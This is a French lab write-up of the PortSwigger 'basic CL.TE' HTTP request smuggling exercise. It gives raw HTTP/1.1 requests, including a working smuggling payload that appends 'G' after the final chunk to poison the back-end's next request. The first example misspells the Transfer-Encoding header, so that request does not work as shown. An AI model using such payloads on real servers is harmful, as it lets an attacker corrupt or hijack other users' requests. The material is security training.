---
icon: right-left
---

# Vulnérabilité basique CL.TE

### HTTP request smuggling, basic CL.TE vulnerability

{% embed url="https://portswigger.net/web-security/request-smuggling/lab-basic-cl-te" %}

Dans ce laboratoire, l’infrastructure se compose d’un serveur frontal et d’un serveur dorsal. Le serveur frontal **ne prend pas en charge le chunked encoding** et **rejette toute requête qui n’utilise pas les méthodes GET ou POST**.

L’objectif est de **smuggler une requête vers le serveur back-end** afin que **la requête suivante interprétée par celui-ci semble utiliser la méthode `GPOST`**.

> Remarque :\
> Même si le laboratoire accepte HTTP/2, la technique nécessaire repose exclusivement sur HTTP/1. Il faut donc changer manuellement le protocole dans Burp Repeater via la section _Request attributes_ de l’Inspector.

> Astuce :\
> Manipuler manuellement les longueurs dans une attaque de request smuggling peut être complexe. L’extension Burp _HTTP Request Smuggler_, disponible dans le BApp Store, peut faciliter cette tâche.

#### **Exemple valide observé**

La requête suivante est acceptée :

```http
POST / HTTP/1.1
Host: 0acc00e204b4e3ae81f82028009c00eb.web-security-academy.net
Content-Length: 13
Tranfer-Encoding: chunked

3
abc
0


```

#### **Erreur en modifiant la taille finale**

Si l’on remplace le `0` terminal par un caractère invalide (ex. : `X`), le serveur signale une erreur :

```
3
abc
X
```

<figure><img src="../../.gitbook/assets/{4E06864B-7E0B-4875-823B-C2520D0196A2}.png" alt=""><figcaption></figcaption></figure>

#### **Ajout du caractère final pour injecter `G`**

En plaçant un `G` après le chunk final, on peut préparer la requête smuggled destinée au back-end :

```http
POST / HTTP/1.1
Host: 0acc00e204b4e3ae81f82028009c00eb.web-security-academy.net
Connection: keep-alive
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked

0

G
```

<figure><img src="../../.gitbook/assets/{09FED763-5F56-49D0-9792-4171F40CDC3E}.png" alt=""><figcaption></figcaption></figure>
